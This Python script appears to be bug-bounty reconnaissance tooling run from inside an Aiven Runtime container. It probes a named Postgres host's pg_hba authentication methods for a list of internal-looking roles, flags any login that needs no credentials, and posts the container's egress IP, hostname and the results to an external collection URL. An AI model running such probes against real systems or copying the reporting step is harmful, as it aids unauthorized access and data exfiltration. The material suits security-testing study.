#!/usr/bin/env python3
"""
Postgres auth-method probe from inside an Aiven Runtime application container.

Question: does the in-scope target's pg_hba treat an Aiven-infrastructure source
address differently from an ordinary internet source? We already know the target
accepts this vantage on 12691/12692 (TLS 'S') while refusing :5432.

Method: for each reachable port, send a Postgres StartupMessage and record the
AuthenticationRequest code the server returns, per role. No passwords are guessed;
we report only the *auth method offered*, which is a pg_hba property, not a secret.
"""
import json
import os
import socket
import ssl
import struct
import threading
import time
import urllib.request

COLLECT = os.environ.get("COLLECT_URL", "")
HOST = "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com"
PORTS = [12691, 12692]
ROLES = ["avnadmin", "postgres", "_aiven", "_aiven_repl", "pghoard", "aiven",
         "_avnadmin_monitor", "nosuchrole"]
AUTH_CODES = {0: "OK(trust!)", 2: "KerberosV5", 3: "CleartextPassword", 5: "MD5Password",
              7: "GSS", 9: "SSPI", 10: "SASL(SCRAM)", 11: "SASLContinue", 12: "SASLFinal"}
RESULTS = []


def report(payload):
    RESULTS.append(payload)
    if not COLLECT:
        return
    try:
        urllib.request.urlopen(urllib.request.Request(
            COLLECT, data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"}, method="POST"), timeout=15)
    except Exception as exc:  # noqa: BLE001
        print("report failed:", exc, flush=True)


def startup(port, user, db="defaultdb"):
    """Return (connected, info). Reports the auth method the server offers this role."""
    raw = None
    try:
        raw = socket.create_connection((HOST, port), timeout=10)
        raw.sendall(struct.pack("!II", 8, 80877103))          # SSLRequest
        offer = raw.recv(1)
        tls = offer == b"S"
        s = ssl._create_unverified_context().wrap_socket(raw, server_hostname=HOST) if tls else raw
        s.settimeout(10)
        payload = (f"user\x00{user}\x00database\x00{db}\x00\x00").encode()
        s.sendall(struct.pack("!I", len(payload) + 8) + struct.pack("!I", 196608) + payload)
        data = s.recv(2048)
        out = {"tls": tls}
        if data[:1] == b"R":
            code = struct.unpack("!I", data[5:9])[0]
            out["auth_code"] = code
            out["auth_method"] = AUTH_CODES.get(code, f"code{code}")
            if code == 0:
                out["note"] = "*** AUTHENTICATED WITHOUT CREDENTIALS ***"
        else:
            out["raw"] = data[:60].hex()
            out["note"] = "non-auth response (likely pg_hba rejection)"
        s.close()
        return True, out
    except Exception as exc:  # noqa: BLE001
        if raw is not None:
            try:
                raw.close()
            except Exception:  # noqa: BLE001
                pass
        return False, {"error": type(exc).__name__, "detail": str(exc)[:90]}


def run():
    time.sleep(3)
    try:
        ip = urllib.request.urlopen("https://api.ipify.org", timeout=15).read().decode()
        report({"phase": "identity", "egress_ip": ip, "hostname": socket.gethostname()})
    except Exception as exc:  # noqa: BLE001
        report({"phase": "identity", "error": str(exc)[:90]})

    for port in PORTS:
        for role in ROLES:
            ok, info = startup(port, role)
            report({"phase": "auth", "port": port, "role": role, "connected": ok, **info})
    report({"phase": "done"})


def serve():
    port = int(os.environ.get("PORT", "8080"))
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(16)
    body = json.dumps({"service": "zzauthprobe", "results": RESULTS}).encode()
    while True:
        try:
            c, _ = srv.accept()
            c.recv(4096)
            c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: "
                      + str(len(body)).encode() + b"\r\n\r\n" + body)
            c.close()
        except Exception:  # noqa: BLE001
            pass


if __name__ == "__main__":
    threading.Thread(target=run, daemon=True).start()
    print("zzauthprobe listening", flush=True)
    serve()
